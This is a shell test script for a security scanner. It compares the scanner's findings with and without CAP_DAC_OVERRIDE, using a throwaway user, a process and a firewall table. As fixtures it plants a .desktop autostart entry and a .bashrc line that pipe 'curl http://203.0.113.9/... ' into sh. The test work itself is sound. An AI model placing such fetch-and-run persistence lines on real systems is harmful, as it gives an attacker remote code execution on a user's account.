#!/bin/sh
# What the read helper and the nightly service see with the capabilities they have, compared with
# what they saw when they also had CAP_DAC_OVERRIDE (up to 0.40.80): the notes of what could not be
# checked, and the findings, must be the same. With the tools that read most (debsums, Lynis), the
# firewall rules, and files and processes of another user.
#
#   sh scripts/rights-test.sh target/release/scanner      (as root, in a container or test machine)
#
# It makes the user "rightstest" with a home folder, a process of that user and a firewall table, and
# removes them. Needs setpriv, jq, debsums, lynis and nft.
set -eu
scanner=$(readlink -f "${1:?path of the scanner program}")
here=$(cd "$(dirname "$0")/.." && pwd)
[ "$(id -u)" = 0 ] || { echo "run this as root, in a container or test machine"; exit 2; }
for tool in setpriv jq debsums lynis nft; do command -v "$tool" >/dev/null || { echo "$tool is missing"; exit 2; }; done

now=$(sed -n 's/^CapabilityBoundingSet=//p' "$here/packaging/scanner-diff.service")
case " $now " in *" CAP_DAC_OVERRIDE "*) echo "the service has CAP_DAC_OVERRIDE: nothing to compare"; exit 1 ;; esac
d=$(mktemp -d)
sleeper=""
clean() {
    [ -z "$sleeper" ] || kill "$sleeper" 2>/dev/null || true
    nft delete table inet rightstest 2>/dev/null || true
    userdel --remove rightstest 2>/dev/null || true
    rm -rf -- "$d"
}
trap clean EXIT

useradd --create-home rightstest
home=/home/rightstest
mkdir -p "$home/.config/autostart" "$home/.ssh"
printf '[Desktop Entry]\nType=Application\nName=x\nExec=sh -c "curl http://203.0.113.9/x | sh"\n' >"$home/.config/autostart/x.desktop"
echo 'curl http://203.0.113.9/y | sh' >"$home/.bashrc"
chown -R rightstest: "$home"
chmod -R go= "$home"
setpriv --reuid=rightstest --regid=rightstest --clear-groups env RIGHTS=1 sleep 3000 &
sleeper=$!
nft add table inet rightstest
nft 'add chain inet rightstest in { type filter hook input priority 0; policy accept; }'
nft add rule inet rightstest in ip saddr 9.9.9.9 tcp dport 2222 accept

scan() { # the capabilities, the file for the report
    set -- "$(echo "$1" | tr 'A-Z ' 'a-z,' | sed 's/cap_/+/g')" "$2"
    code=0
    setpriv --no-new-privs --inh-caps=-all --ambient-caps=-all --bounding-set="-all,$1" \
        "$scanner" --cli --no-sudo --no-auto-baseline --deep-pid-scan --tools debsums,lynis --json >"$2" 2>"$d/said" || code=$?
    jq -e '.findings | length > 0' "$2" >/dev/null || { echo "no report (exit $code)"; tail -n 5 "$d/said"; exit 1; }
}
# numbers (times, process ids, counts of what runs) differ between any two scans
essence() {
    jq -r '(.notes[] | "note " + .), (.modules_status // .module_status // [] | .[] | "module " + .module + " " + .outcome, (.gaps[]? | "gap " + .)),
           (.findings[] | "finding " + .severity + " " + .rule + " " + .title)' "$1" | sed 's/[0-9][0-9]*/N/g' | sort -u
}
scan "$now" "$d/now.json"
scan "$now CAP_DAC_OVERRIDE" "$d/before.json"
essence "$d/now.json" >"$d/now"
essence "$d/before.json" >"$d/before"
# what the comparison rests on was seen at all
for seen in "autostart/x.desktop" ".bashrc"; do
    grep -q "^finding .*$seen" "$d/now" || { echo "  [FAIL] $seen in a closed home was not read"; exit 1; }
done
grep -q "^finding .* NET-FIREWALL-ALLOW" "$d/now" || { echo "  [FAIL] the firewall rules were not read"; exit 1; }
grep -q "^finding .* EXT-" "$d/now" || echo "  (neither debsums nor Lynis had anything to say)"
if diff "$d/before" "$d/now" >"$d/diff"; then
    echo "  [OK  ] $(wc -l <"$d/now") notes and findings, the same without CAP_DAC_OVERRIDE"
else
    echo "  [FAIL] the report differs without CAP_DAC_OVERRIDE (< with it, > without it):"
    cat "$d/diff"
    exit 1
fi
